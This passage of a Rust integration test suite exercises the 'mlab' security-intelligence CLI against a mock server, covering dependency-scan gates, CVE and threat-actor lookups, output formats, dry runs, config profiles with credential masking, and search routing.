    let cargo = home.path.join("Cargo.lock");
    std::fs::write(&npm, "{}").unwrap();
    std::fs::write(&cargo, "[[package]]").unwrap();

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            npm.to_str().unwrap(),
            cargo.to_str().unwrap(),
            "--fail-on",
            "high",
        ],
    );

    assert_eq!(out.status.code(), Some(7), "stdout: {}", stdout(&out));
    let requests = server.requests();
    assert_eq!(requests.len(), 2);
    assert!(requests[0].path.contains("filename=package-lock.json"));
    assert!(requests[1].path.contains("filename=Cargo.lock"));
}

#[test]
fn fail_on_stays_quiet_below_its_threshold() {
    let server = TestServer::start(|_| json(&scan_payload(MEDIUM_VECTOR)));
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("Cargo.lock");
    std::fs::write(&lockfile, "[[package]]").unwrap();

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
            "--fail-on",
            "high",
        ],
    );

    // 5.5 is medium: reported, but it does not fail the build.
    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(stdout(&out).contains("medium"), "stdout: {}", stdout(&out));
}

#[test]
fn an_incomplete_scan_can_never_satisfy_a_gate() {
    // `ok:false` means "not scanned", and the API says so explicitly. Treating
    // it as clean would turn an outage into a green build.
    let server = TestServer::start(|_| {
        json(
            r#"{"hash":"abc","cached":false,"count":2,"truncated":false,"outage":true,
                "packages":[{"name":"a"},{"name":"b"}],
                "results":[{"ok":false,"unqueryable":true},{"ok":true,"vulns":[]}]}"#,
        )
    });
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("Cargo.lock");
    std::fs::write(&lockfile, "[[package]]").unwrap();

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
            "--fail-on",
            "critical",
        ],
    );

    assert!(!out.status.success(), "an incomplete scan must not pass");
    assert_ne!(out.status.code(), Some(7), "it is an outage, not a finding");
    assert!(
        stderr(&out).contains("incomplete"),
        "stderr: {}",
        stderr(&out)
    );
}

#[test]
fn the_gate_still_fires_in_json_mode() {
    // A CI job asking for machine-readable output must not lose its gate.
    let server = TestServer::start(|_| json(&scan_payload(CRITICAL_VECTOR)));
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("Cargo.lock");
    std::fs::write(&lockfile, "[[package]]").unwrap();

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
            "--fail-on",
            "critical",
            "--json",
        ],
    );

    assert_eq!(out.status.code(), Some(7));
    serde_json::from_str::<serde_json::Value>(&stdout(&out)).expect("stdout stays valid JSON");
}

#[test]
fn an_unknown_threshold_is_refused_before_scanning() {
    let server = TestServer::start(|_| json(&scan_payload(CRITICAL_VECTOR)));
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("Cargo.lock");
    std::fs::write(&lockfile, "x").unwrap();

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
            "--fail-on",
            "spicy",
        ],
    );

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(server.requests().is_empty(), "nothing should be scanned");
}

#[test]
fn a_lockfile_can_arrive_on_stdin() {
    let server = TestServer::start(|_| json(&scan_payload(MEDIUM_VECTOR)));
    let home = TempHome::new("https://unused.example");

    let out = mlab_stdin(
        &home,
        &["--cve-hostname", &server.url, "sbom", "scan", "-"],
        "{\"lockfileVersion\":3}",
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(server.requests()[0].body, "{\"lockfileVersion\":3}");
}

#[test]
fn a_vuln_token_is_sent_as_a_bearer_credential() {
    let server = TestServer::start(|_| json(&scan_payload(MEDIUM_VECTOR)));
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("Cargo.lock");
    std::fs::write(&lockfile, "x").unwrap();

    let out = mlab_env(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
        ],
        &[("MLAB_VULN_TOKEN", "vt_secret")],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        server.requests()[0]
            .headers
            .get("authorization")
            .map(String::as_str),
        Some("Bearer vt_secret")
    );
}

// ── Package queries ───────────────────────────────────────────────────────

#[test]
fn a_purl_query_is_sent_as_a_package_coordinate() {
    let server = TestServer::start(|_| json(r#"{"vulns":[]}"#));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "vuln",
            "query",
            "pkg:cargo/time",
            "--version",
            "0.1.0",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let request = &server.requests()[0];
    assert_eq!(request.route_path(), "/api/v2/query");
    let body: serde_json::Value = serde_json::from_str(&request.body).expect("json body");
    assert_eq!(body["package"]["purl"], "pkg:cargo/time");
    assert_eq!(body["version"], "0.1.0");
    assert!(
        stdout(&out).contains("No known vulnerabilities"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn an_ecosystem_and_name_pair_also_works() {
    let server = TestServer::start(|_| json(r#"{"vulns":[]}"#));
    let home = TempHome::new("https://unused.example");

    mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "vuln",
            "query",
            "crates.io/time",
        ],
    );

    let body: serde_json::Value = serde_json::from_str(&server.requests()[0].body).expect("json");
    assert_eq!(body["package"]["ecosystem"], "crates.io");
    assert_eq!(body["package"]["name"], "time");
}

#[test]
fn something_that_is_not_a_coordinate_is_refused_locally() {
    let server = TestServer::start(|_| json(r#"{"vulns":[]}"#));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "vuln",
            "query",
            "just-a-name",
        ],
    );

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(server.requests().is_empty());
}

#[test]
fn an_upstream_outage_is_not_reported_as_a_clean_package() {
    // 503 from the OSV proxy means "we could not look", which the API documents
    // as something a caller must never read as "no vulnerabilities".
    let server = TestServer::start(|_| error(503, "upstream rate limited"));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "vuln",
            "query",
            "pkg:cargo/time",
        ],
    );

    assert!(!out.status.success(), "stdout: {}", stdout(&out));
    assert!(!stdout(&out).contains("No known vulnerabilities"));
}

// ── Reference routes ──────────────────────────────────────────────────────

#[test]
fn export_uses_the_paths_that_actually_exist() {
    // The Node SDK documents /api/v1/export/csv and /api/v1/rss; neither is a
    // route on the host. CSV lives at the site root, and so does the feed.
    for (format, expected) in [("csv", "/export/csv"), ("rss", "/rss")] {
        let server = TestServer::start(|_| json("id,summary\n"));
        let home = TempHome::new("https://unused.example");

        let out = mlab(
            &home,
            &[
                "--cve-hostname",
                &server.url,
                "cve",
                "export",
                "openssl",
                "--format",
                format,
                "--severity",
                "HIGH",
            ],
        );

        assert!(out.status.success(), "stderr: {}", stderr(&out));
        let request = &server.requests()[0];
        assert_eq!(request.route_path(), expected);
        assert!(request.path.contains("q=openssl"), "path: {}", request.path);
        assert!(
            request.path.contains("severity=HIGH"),
            "path: {}",
            request.path
        );
    }
}

#[test]
fn the_dump_forwards_its_filters_and_prints_raw() {
    let server = TestServer::start(|_| json(r#"[{"id":"CVE-2026-1"}]"#));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "cve",
            "dump",
            "--date-start",
            "2026-01-01",
            "--min-cvss",
            "7",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let path = &server.requests()[0].path;
    assert!(path.starts_with("/api/v1/cve/dump?"), "path: {path}");
    assert!(path.contains("dateStart=2026-01-01"), "path: {path}");
    assert!(path.contains("minCvss=7"), "path: {path}");
    serde_json::from_str::<serde_json::Value>(&stdout(&out)).expect("raw JSON on stdout");
}

#[test]
fn a_rate_limited_dump_reports_the_wait() {
    let server = TestServer::start(|_| error(429, "slow down").header("Retry-After", "900"));
    let home = TempHome::new("https://unused.example");

    let out = mlab(&home, &["--cve-hostname", &server.url, "cve", "dump"]);

    assert_eq!(out.status.code(), Some(EXIT_QUOTA));
    assert!(stderr(&out).contains("900"), "stderr: {}", stderr(&out));
}

#[test]
fn the_reference_routes_are_reachable() {
    for (args, expected) in [
        (vec!["cve", "stats"], "/api/v1/stats"),
        (vec!["cve", "sources"], "/api/v1/sources"),
        (vec!["cve", "advisories"], "/api/v1/advisories"),
    ] {
        let server = TestServer::start(|_| json(r#"[{"name":"NVD","count":3}]"#));
        let home = TempHome::new("https://unused.example");

        let mut full = vec!["--cve-hostname", &server.url];
        full.extend(args.iter());
        let out = mlab(&home, &full);

        assert!(out.status.success(), "{args:?} → {}", stderr(&out));
        assert_eq!(server.requests()[0].route_path(), expected, "for {args:?}");
    }
}

#[test]
fn vendor_months_are_charted() {
    let server = TestServer::start(|_| {
        json(r#"{"vendor":"microsoft","year":2026,"months":[5,0,12,3,0,0,0,0,0,0,0,1]}"#)
    });
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "cve",
            "vendor",
            "microsoft",
            "--year",
            "2026",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        server.requests()[0].route_path(),
        "/api/v1/vendor/microsoft/months"
    );
    assert!(server.requests()[0].path.contains("year=2026"));
    let rendered = stdout(&out);
    assert!(rendered.contains("Mar"), "stdout: {rendered}");
    assert!(rendered.contains("12"), "stdout: {rendered}");
}

// ── Threat actors ─────────────────────────────────────────────────────────

const ACTOR_LIST: &str = r#"{"count":2,"total":2,"limit":100,"offset":0,"items":[
  {"id":"1","slug":"apt28","primary_name":"APT28","suspected_origin":"Russia",
   "motivation":["Information theft and espionage"],"targets_sectors":["Government"],
   "targets_countries":["Ukraine"],"tlp":"WHITE","is_published":true},
  {"id":"2","slug":"lazarus","primary_name":"Lazarus Group","suspected_origin":"North Korea",
   "motivation":["Financial gain"],"targets_sectors":["Financial"],"targets_countries":[],
   "tlp":"WHITE","is_published":true}]}"#;

#[test]
fn actor_list_filters_on_origin_not_country() {
    // The API parameter is `origin`; sending `country` would be ignored and the
    // user would get the unfiltered list believing it was filtered.
    let server = TestServer::start(|_| json(ACTOR_LIST));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--actors-hostname",
            &server.url,
            "actor",
            "list",
            "--origin",
            "Russia",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    let path = &server.requests()[0].path;
    assert!(path.starts_with("/api/v1/actors?"), "path: {path}");
    assert!(path.contains("origin=Russia"), "path: {path}");
    assert!(!path.contains("country="), "path: {path}");
    assert!(stdout(&out).contains("APT28"), "stdout: {}", stdout(&out));
}

#[test]
fn country_is_accepted_as_an_alias_and_still_sends_origin() {
    let server = TestServer::start(|_| json(ACTOR_LIST));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--actors-hostname",
            &server.url,
            "actor",
            "list",
            "--country",
            "Russia",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(server.requests()[0].path.contains("origin=Russia"));
}

#[test]
fn actor_list_forwards_every_documented_filter() {
    let server = TestServer::start(|_| json(ACTOR_LIST));
    let home = TempHome::new("https://unused.example");

    mlab(
        &home,
        &[
            "--actors-hostname",
            &server.url,
            "actor",
            "list",
            "--motivation",
            "Financial gain",
            "--sector",
            "Financial",
            "--updated-since",
            "2026-01-01T00:00:00Z",
            "--limit",
            "50",
            "--offset",
            "100",
        ],
    );

    let path = &server.requests()[0].path;
    for expected in [
        "motivation=Financial%20gain",
        "sector=Financial",
        "updated_since=2026-01-01",
        "limit=50",
        "offset=100",
    ] {
        assert!(path.contains(expected), "missing {expected} in {path}");
    }
}

#[test]
fn actor_list_says_when_more_pages_exist() {
    let server = TestServer::start(|_| {
        json(
            r#"{"count":1,"total":250,"limit":1,"offset":0,"items":[
                 {"slug":"apt28","primary_name":"APT28","suspected_origin":"Russia","motivation":[]}]}"#,
        )
    });
    let home = TempHome::new("https://unused.example");

    let out = mlab(&home, &["--actors-hostname", &server.url, "actor", "list"]);

    assert!(
        stdout(&out).contains("--offset"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn actor_detail_renders_the_whole_bundle() {
    let server = TestServer::start(|_| {
        json(
            r#"{"actor":{"slug":"apt28","primary_name":"APT28","description":"A long running espionage group.",
                 "suspected_origin":"Russia","first_seen":"2004","tlp":"WHITE",
                 "motivation":["Information theft and espionage"],"targets_sectors":["Government","Defence"],
                 "targets_countries":["Ukraine"]},
                "aliases":[{"alias":"Fancy Bear","source":"CrowdStrike"},{"alias":"Sofacy"}],
                "external_refs":[{"source":"mitre","external_id":"G0007"}],
                "references":[{"title":"ETDA card","url":"https://x.test/apt28"}],
                "cves":["CVE-2023-23397"],
                "tools":[{"mitre_id":"S0002","name":"Mimikatz","kind":"tool","url":"https://x.test"}],
                "techniques":[{"mitre_id":"T1566","name":"Phishing","tactic":"Initial Access","is_sub":false}]}"#,
        )
    });
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &["--actors-hostname", &server.url, "actor", "get", "apt28"],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(server.requests()[0].route_path(), "/api/v1/actors/apt28");
    let rendered = stdout(&out);
    for expected in [
        "APT28",
        "Fancy Bear",
        "CVE-2023-23397",
        "Mimikatz",
        "T1566",
        "espionage group",
    ] {
        assert!(
            rendered.contains(expected),
            "missing {expected} in: {rendered}"
        );
    }
}

#[test]
fn a_missing_actor_is_an_error_despite_the_200() {
    // This host answers `{"error":"not_found"}` with a success status.
    let server = TestServer::start(|_| json(r#"{"error":"not_found"}"#));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &["--actors-hostname", &server.url, "actor", "get", "nope"],
    );

    assert_eq!(
        out.status.code(),
        Some(EXIT_NOT_FOUND),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn actors_by_cve_uses_the_reverse_lookup_route() {
    let server = TestServer::start(|_| {
        json(
            r#"{"cve_id":"CVE-2023-23397","count":1,
                "actors":[{"slug":"apt28","primary_name":"APT28","suspected_origin":"Russia"}],
                "vuln_url":"https://vuln.mlab.sh/cve/CVE-2023-23397"}"#,
        )
    });
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--actors-hostname",
            &server.url,
            "actor",
            "by-cve",
            "cve-2023-23397",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    // Lower-case input is normalised before the call.
    assert_eq!(
        server.requests()[0].route_path(),
        "/api/v1/cves/CVE-2023-23397/actors"
    );
    let rendered = stdout(&out);
    assert!(rendered.contains("APT28"), "stdout: {rendered}");
    assert!(rendered.contains("vuln.mlab.sh"), "stdout: {rendered}");
}

#[test]
fn a_sequence_shorter_than_the_api_accepts_is_refused() {
    // The host's own pattern is CVE-\d{4}-\d{4,7}; a three-digit tail is a 400
    // waiting to happen, so it never leaves the machine.
    let server = TestServer::start(|_| json(r#"{"actors":[]}"#));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--actors-hostname",
            &server.url,
            "actor",
            "by-cve",
            "CVE-2026-1",
        ],
    );

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(server.requests().is_empty());
}

#[test]
fn a_malformed_cve_never_reaches_the_network() {
    let server = TestServer::start(|_| json(r#"{"actors":[]}"#));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--actors-hostname",
            &server.url,
            "actor",
            "by-cve",
            "CVE-23-1",
        ],
    );

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(server.requests().is_empty(), "nothing should be requested");
}

#[test]
fn no_documented_actor_is_stated_rather_than_left_blank() {
    let server = TestServer::start(|_| json(r#"{"cve_id":"CVE-2026-0001","count":0,"actors":[]}"#));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--actors-hostname",
            &server.url,
            "actor",
            "by-cve",
            "CVE-2026-0001",
        ],
    );

    assert!(out.status.success());
    assert!(
        stdout(&out).contains("No actor is documented"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn actor_views_carry_the_dataset_attribution() {
    // The data is CC BY-NC-SA 4.0; rendering it without credit breaches it.
    let server = TestServer::start(|_| json(ACTOR_LIST));
    let home = TempHome::new("https://unused.example");

    let out = mlab(&home, &["--actors-hostname", &server.url, "actor", "list"]);

    assert!(
        stdout(&out).contains("CC BY-NC-SA 4.0"),
        "stdout: {}",
        stdout(&out)
    );
    assert!(
        stdout(&out).contains("MITRE ATT&CK"),
        "stdout: {}",
        stdout(&out)
    );
}

#[test]
fn the_stix_bundle_and_bulk_exports_come_out_raw() {
    for (args, expected) in [
        (vec!["actor", "stix", "apt28"], "/actors/apt28.stix.json"),
        (
            vec!["actor", "export", "--format", "csv"],
            "/export/actors.csv",
        ),
        (
            vec!["actor", "export", "--format", "jsonl"],
            "/export/actors.jsonl",
        ),
    ] {
        let server = TestServer::start(|_| json(r#"{"type":"bundle"}"#));
        let home = TempHome::new("https://unused.example");

        let mut full = vec!["--actors-hostname", &server.url];
        full.extend(args.iter());
        let out = mlab(&home, &full);

        assert!(out.status.success(), "{args:?} → {}", stderr(&out));
        assert_eq!(server.requests()[0].route_path(), expected, "for {args:?}");
        assert_eq!(stdout(&out).trim(), r#"{"type":"bundle"}"#, "for {args:?}");
    }
}

#[test]
fn actor_json_output_stays_machine_readable() {
    let server = TestServer::start(|_| json(ACTOR_LIST));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &["--actors-hostname", &server.url, "actor", "list", "--json"],
    );

    let parsed: serde_json::Value = serde_json::from_str(&stdout(&out)).expect("valid json");
    assert_eq!(parsed["items"][0]["slug"], "apt28");
}

// ── Output formats ────────────────────────────────────────────────────────

#[test]
fn limits_render_as_csv() {
    let server = TestServer::start(|req| {
        let scan_type = req.route_path().rsplit('/').next().unwrap();
        json(&format!(
            r#"{{"scan_type":"{scan_type}","remaining":98,"total":100}}"#
        ))
    });
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["-o", "csv", "limits", "domain"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        stdout(&out).trim(),
        "scan_type,remaining,total\ndomain,98,100"
    );
}

#[test]
fn a_cve_search_renders_as_csv() {
    let server = TestServer::start(|_| {
        json(
            r#"{"total_results":1,"results_per_page":20,"start_index":0,
                "cves":[{"id":"CVE-2026-0001","description":"a, comma","published":"2026-01-01",
                         "cvss_score":9.8,"cvss_severity":"CRITICAL","in_kev":true}]}"#,
        )
    });
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "-o",
            "csv",
            "--cve-hostname",
            &server.url,
            "cve",
            "search",
            "x",
        ],
    );

    let text = stdout(&out);
    assert!(
        text.starts_with("id,published,severity,cvss,in_kev,description"),
        "{text}"
    );
    // A comma inside a field must be quoted, not shift every later column.
    assert!(text.contains(r#""a, comma""#), "{text}");
}

#[test]
fn a_dependency_scan_renders_as_csv() {
    let server = TestServer::start(|_| json(&scan_payload(CRITICAL_VECTOR)));
    let home = TempHome::new("https://unused.example");
    let lockfile = home.path.join("Cargo.lock");
    std::fs::write(&lockfile, "x").unwrap();

    let out = mlab(
        &home,
        &[
            "-o",
            "csv",
            "--cve-hostname",
            &server.url,
            "sbom",
            "scan",
            lockfile.to_str().unwrap(),
        ],
    );

    let text = stdout(&out);
    assert!(
        text.starts_with("package,version,ecosystem,advisory,cve,cvss,severity,fixed,summary"),
        "{text}"
    );
    assert!(
        text.contains("left-pad,1.0.0,npm,GHSA-x,CVE-2026-1,9.8,critical,1.2.3"),
        "{text}"
    );
}

#[test]
fn actors_and_certificates_render_as_csv() {
    let actors = TestServer::start(|_| json(ACTOR_LIST));
    let home = TempHome::new("https://unused.example");
    let out = mlab(
        &home,
        &[
            "-o",
            "csv",
            "--actors-hostname",
            &actors.url,
            "actor",
            "list",
        ],
    );
    assert!(
        stdout(&out).starts_with("slug,name,origin,motivation,sectors,countries"),
        "{}",
        stdout(&out)
    );
    assert!(
        stdout(&out).contains("apt28,APT28,Russia"),
        "{}",
        stdout(&out)
    );

    let certs = TestServer::start(|_| {
        json(
            r#"[{"common_name":"www.example.com","issuer_name":"C=US, O=DigiCert Inc, CN=DigiCert G2",
                 "not_before":"2026-01-15T00:00:00","not_after":"2027-01-15T23:59:59",
                 "name_value":"www.example.com","serial_number":"01"}]"#,
        )
    });
    let home = TempHome::new(&certs.url);
    let out = mlab(&home, &["-o", "csv", "ssl", "example.com"]);
    assert!(
        stdout(&out).starts_with("common_name,not_before,not_after,issuer,serial"),
        "{}",
        stdout(&out)
    );
    assert!(
        stdout(&out).contains("www.example.com,2026-01-15,2027-01-15,DigiCert G2,01"),
        "{}",
        stdout(&out)
    );
}

#[test]
fn csv_is_refused_where_it_would_be_meaningless() {
    // Better an explicit refusal than a table nothing can parse.
    let server = TestServer::start(|_| json(r#"{"ip":"8.8.8.8","reserved":false}"#));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["-o", "csv", "scan", "ip", "8.8.8.8"]);

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(
        stderr(&out).contains("--output json"),
        "stderr: {}",
        stderr(&out)
    );
    assert!(
        server.requests().is_empty(),
        "it must refuse before calling"
    );
}

#[test]
fn output_json_matches_the_per_command_flag() {
    let server = TestServer::start(|_| json(r#"{"ip":"8.8.8.8","reserved":false,"isp":"Google"}"#));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["-o", "json", "scan", "ip", "8.8.8.8"]);

    let parsed: serde_json::Value = serde_json::from_str(&stdout(&out)).expect("valid json");
    assert_eq!(parsed["isp"], "Google");
}

// ── Dry run ───────────────────────────────────────────────────────────────

#[test]
fn a_dry_run_describes_the_request_and_sends_nothing() {
    let server = TestServer::start(|_| json("{}"));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["--dry-run", "scan", "ip", "8.8.8.8"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        stdout(&out).trim(),
        format!("GET {}/api/v1/scan/ip?ip=8.8.8.8", server.url)
    );
    assert!(server.requests().is_empty(), "nothing should be sent");
}

#[test]
fn a_dry_run_shows_the_method_for_a_write() {
    let server = TestServer::start(|_| json("{}"));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["--dry-run", "scan", "domain", "example.com"]);

    assert!(
        stdout(&out).trim().starts_with("POST "),
        "stdout: {}",
        stdout(&out)
    );
    assert!(server.requests().is_empty());
}

#[test]
fn a_dry_run_reaches_the_auxiliary_hosts_too() {
    let server = TestServer::start(|_| json("{}"));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &["--dry-run", "--cve-hostname", &server.url, "cve", "latest"],
    );

    assert_eq!(
        stdout(&out).trim(),
        format!("GET {}/api/v1/cve/latest", server.url)
    );
}

// ── Profiles ──────────────────────────────────────────────────────────────

fn home_with_profiles(server_url: &str) -> TempHome {
    let home = TempHome::with_key(server_url, "base-key");
    let path = home.path.join(".mlab").join("conf.yml");
    let existing = std::fs::read_to_string(&path).unwrap();
    std::fs::write(
        &path,
        format!("{existing}profiles:\n  work:\n    api_key: work-key\n"),
    )
    .unwrap();
    home
}

#[test]
fn a_profile_swaps_the_credential_it_overrides() {
    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = home_with_profiles(&server.url);

    let out = mlab(&home, &["--profile", "work", "whoami"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        server.requests()[0]
            .headers
            .get("authorization")
            .map(String::as_str),
        Some("token work-key")
    );
}

#[test]
fn without_a_profile_the_base_credential_is_used() {
    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = home_with_profiles(&server.url);

    mlab(&home, &["whoami"]);

    assert_eq!(
        server.requests()[0]
            .headers
            .get("authorization")
            .map(String::as_str),
        Some("token base-key")
    );
}

#[test]
fn an_unknown_profile_is_an_error_not_a_silent_fallback() {
    // Falling back would run the command against the wrong organisation.
    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = home_with_profiles(&server.url);

    let out = mlab(&home, &["--profile", "typo", "whoami"]);

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(
        stderr(&out).contains("work"),
        "it should list what exists: {}",
        stderr(&out)
    );
    assert!(server.requests().is_empty());
}

#[test]
fn a_profile_can_come_from_the_environment() {
    let server = TestServer::start(|_| json(WHOAMI_OK));
    let home = home_with_profiles(&server.url);

    mlab_env(&home, &["whoami"], &[("MLAB_PROFILE", "work")]);

    assert_eq!(
        server.requests()[0]
            .headers
            .get("authorization")
            .map(String::as_str),
        Some("token work-key")
    );
}

// ── Config command ────────────────────────────────────────────────────────

#[test]
fn config_path_prints_the_file_it_reads() {
    let home = TempHome::new("https://mlab.sh");
    let out = mlab(&home, &["config", "path"]);
    assert!(out.status.success());
    assert!(
        stdout(&out).trim().ends_with(".mlab/conf.yml"),
        "{}",
        stdout(&out)
    );
}

#[test]
fn config_masks_credentials_by_default() {
    let home = TempHome::with_key("https://mlab.sh", "mlab_abcdefghijklmnop");

    let listed = mlab(&home, &["config", "list"]);
    assert!(
        !stdout(&listed).contains("abcdefghij"),
        "secret leaked: {}",
        stdout(&listed)
    );
    assert!(stdout(&listed).contains("mlab…mnop"), "{}", stdout(&listed));

    let got = mlab(&home, &["config", "get", "api_key"]);
    assert_eq!(stdout(&got).trim(), "mlab…mnop");
}

#[test]
fn config_reveals_a_credential_only_when_asked() {
    let home = TempHome::with_key("https://mlab.sh", "mlab_abcdefghijklmnop");

    let out = mlab(&home, &["config", "get", "api_key", "--reveal"]);

    assert_eq!(stdout(&out).trim(), "mlab_abcdefghijklmnop");
}

#[test]
fn config_set_writes_the_file_and_survives_a_reread() {
    let home = TempHome::new("https://mlab.sh");

    let out = mlab(
        &home,
        &["config", "set", "hostname", "https://staging.mlab.sh"],
    );
    assert!(out.status.success(), "stderr: {}", stderr(&out));

    let back = mlab(&home, &["config", "get", "hostname"]);
    assert_eq!(stdout(&back).trim(), "https://staging.mlab.sh");
}

#[test]
fn config_set_can_target_a_profile() {
    let home = TempHome::new("https://mlab.sh");

    mlab(
        &home,
        &["--profile", "work", "config", "set", "api_key", "work-key"],
    );

    assert!(
        read_config(&home).contains("profiles:"),
        "{}",
        read_config(&home)
    );
    let out = mlab(
        &home,
        &["--profile", "work", "config", "get", "api_key", "--reveal"],
    );
    assert_eq!(stdout(&out).trim(), "work-key");
}

#[test]
fn an_unknown_config_key_is_refused_with_the_list_of_valid_ones() {
    let home = TempHome::new("https://mlab.sh");

    let out = mlab(&home, &["config", "get", "banana"]);

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(
        stderr(&out).contains("hostname"),
        "stderr: {}",
        stderr(&out)
    );
}

// ── Unified search ────────────────────────────────────────────────────────

#[test]
fn search_routes_each_shape_to_the_endpoint_that_owns_it() {
    for (query, expected) in [
        ("8.8.8.8", "/api/v1/scan/ip"),
        ("00:11:22:33:44:55", "/api/v1/scan/mac"),
        ("abuse@example.com", "/api/v1/scan/email"),
        ("d41d8cd98f00b204e9800998ecf8427e", "/api/v1/scan/hash"),
        ("+33612345678", "/api/v1/scan/phone"),
        ("https://example.com/x", "/api/v1/scan/url"),
        (
            "0x742d35Cc6634C0532925a3b844Bc454e4438f44e",
            "/api/v1/scan/crypto",
        ),
    ] {
        // One payload that satisfies every renderer the dispatcher may pick.
        let server =
            TestServer::start(|_| json(r#"{"ip":"8.8.8.8","reserved":false,"verdict":"ok"}"#));
        let home = TempHome::new(&server.url);

        let out = mlab(&home, &["search", query]);

        assert!(out.status.success(), "{query} → {}", stderr(&out));
        assert_eq!(server.requests()[0].route_path(), expected, "for {query}");
    }
}

#[test]
fn searching_a_domain_reads_the_report_instead_of_launching_a_scan() {
    // A scan costs quota and takes minutes; `search` must never start one.
    let server = TestServer::start(|_| json(DOMAIN_REPORT));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["search", "example.com"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        server.requests()[0].route_path(),
        "/api/v1/scan/domain/report"
    );
    assert!(
        server.requests().iter().all(|r| r.method == "GET"),
        "{:?}",
        server.routes()
    );
}

#[test]
fn searching_a_cve_goes_to_the_cve_host() {
    let server = TestServer::start(|_| json(r#"{"id":"CVE-2024-3094"}"#));
    let home = TempHome::new("https://unused.example");

    let out = mlab(
        &home,
        &[
            "--cve-hostname",
            &server.url,
            "search",
            "CVE-2024-3094",
            "--json",
        ],
    );

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(
        server.requests()[0].route_path(),
        "/api/v1/cve/CVE-2024-3094"
    );
}

#[test]
fn search_says_what_it_detected() {
    let server = TestServer::start(|_| json(r#"{"ip":"8.8.8.8","reserved":false}"#));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["search", "8.8.8.8"]);

    assert!(
        stderr(&out).contains("IP address"),
        "stderr: {}",
        stderr(&out)
    );
}

#[test]
fn unrecognised_input_is_refused_before_any_request() {
    let server = TestServer::start(|_| json("{}"));
    let home = TempHome::new(&server.url);

    let out = mlab(&home, &["search", "hello world"]);

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
    assert!(server.requests().is_empty());
}

// ── open ──────────────────────────────────────────────────────────────────

#[test]
